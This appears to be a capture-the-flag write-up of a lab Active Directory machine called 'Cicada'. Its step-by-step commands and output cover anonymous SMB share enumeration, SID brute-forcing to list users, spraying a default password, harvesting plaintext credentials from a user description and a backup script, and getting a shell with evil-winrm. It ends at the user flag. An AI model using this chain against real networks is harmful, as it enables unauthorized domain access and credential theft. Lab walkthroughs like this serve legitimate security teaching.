# Cicada

## Goal

Deduce the vulnerability, exploit it to gain access, then escalate privileges

---

## Steps

---

First, I did


```
nmap -Pn [TARGET_IP]
```

Then, after seeing it appeared to be AD, I did


```
enum4linux [TARGET_IP]
```

and saw some info being shared via smb, so next I did


```
smbclient -N -L //[TARGET_IP]/
```


In there, I saw a share called "HR", so I accessed it with


```
smbclient -N //[TARGET_IP]/HR
```


then In there, I saw a text file called "notice from HR", so I grabbed that
using wget, and it boiled down to saying the default account password for new hires is


new hire pass - [DEFAULT_PASSWORD]


Next, I try


```
impacket-lookupsid 'cicada.htb/[GUEST_USER]:@[TARGET_IP]'
```


to get the usernames, and I get


```
[*] Brute forcing SIDs at [TARGET_IP]                                                               
[*] StringBinding ncacn_np:[TARGET_IP][\pipe\lsarpc]                                                
[*] Domain SID is: [DOMAIN_SID]                                            
498: CICADA\Enterprise Read-only Domain Controllers (SidTypeGroup)                                     
500: CICADA\[ADMIN_USER] (SidTypeUser)                                                                
501: CICADA\[GUEST_USER] (SidTypeUser)                                                                        
502: CICADA\[KERBEROS_SERVICE_USER] (SidTypeUser)                                                                       
512: CICADA\Domain Admins (SidTypeGroup)                                                              
513: CICADA\Domain Users (SidTypeGroup)                                                                
514: CICADA\Domain Guests (SidTypeGroup)                                                               
515: CICADA\Domain Computers (SidTypeGroup)                                                            
516: CICADA\Domain Controllers (SidTypeGroup)                                                          
517: CICADA\Cert Publishers (SidTypeAlias)                                                             
518: CICADA\Schema Admins (SidTypeGroup)                                                              
519: CICADA\Enterprise Admins (SidTypeGroup)                                                           
520: CICADA\Group Policy Creator Owners (SidTypeGroup)                                                 
521: CICADA\Read-only Domain Controllers (SidTypeGroup)                                                
522: CICADA\Cloneable Domain Controllers (SidTypeGroup)                                                
525: CICADA\Protected Users (SidTypeGroup)                                                             
526: CICADA\Key Admins (SidTypeGroup)                                                                  
527: CICADA\Enterprise Key Admins (SidTypeGroup)                                                       
553: CICADA\RAS and IAS Servers (SidTypeAlias)                                                         
571: CICADA\Allowed RODC Password Replication Group (SidTypeAlias)                                     
572: CICADA\Denied RODC Password Replication Group (SidTypeAlias)                                      
1000: CICADA\[DC_MACHINE_NAME]$ (SidTypeUser)                                                                  
1101: CICADA\DnsAdmins (SidTypeAlias)                                                                  
1102: CICADA\DnsUpdateProxy (SidTypeGroup)                                                             
1103: CICADA\Groups (SidTypeGroup)                                                                     
1104: CICADA\[ENUM_USER_01] (SidTypeUser)                                                               
1105: CICADA\[ENUM_USER_02] (SidTypeUser)                                                              
1106: CICADA\[FIRST_USER] (SidTypeUser)                                                           
1108: CICADA\[SECOND_USER] (SidTypeUser)                                                              
1109: CICADA\Dev Support (SidTypeGroup)                                                                
1601: CICADA\[THIRD_USER] (SidTypeUser)
```


Next, I make those usernames into users.txt, and I do


```
nxc smb [TARGET_IP] -u users.txt -p '[DEFAULT_PASSWORD]'
```


And in the result, I see


```
SMB         [TARGET_IP]  445    CICADA-DC        [+] cicada.htb\[FIRST_USER]:[DEFAULT_PASSWORD]
```


So next I do


```
enum4linux -u '[FIRST_USER]' -p '[DEFAULT_PASSWORD]' [TARGET_IP]
```


And in that, I see this user in RPC


```
  username: [SECOND_USER]                                                                             
  name: (null)                                                                                         
  acb: '0x00000210'                                                                                    
  description: Just in case I forget my password is [SECOND_USER_PASSWORD]
```


Then I did


```
smbclient //[TARGET_IP]/DEV -U [SECOND_USER]%'[SECOND_USER_PASSWORD]'
```

In there, I found a file called "Backup_script.ps1", so I downloaded that and within that
I found

```
username = "[THIRD_USER]"
password = ConvertTo-SecureString "[THIRD_USER_PASSWORD]" -AsPlainText -Force
```


Next, to verify it works with WinRM, I did


```
nxc winrm [TARGET_IP] -u '[THIRD_USER]' -p '[THIRD_USER_PASSWORD]'
```


And I got "Pwn3d!" which told me yes, so I did


```
evil-winrm -i [TARGET_IP] -u '[THIRD_USER]' -p '[THIRD_USER_PASSWORD]'
```


And then found the user flag.
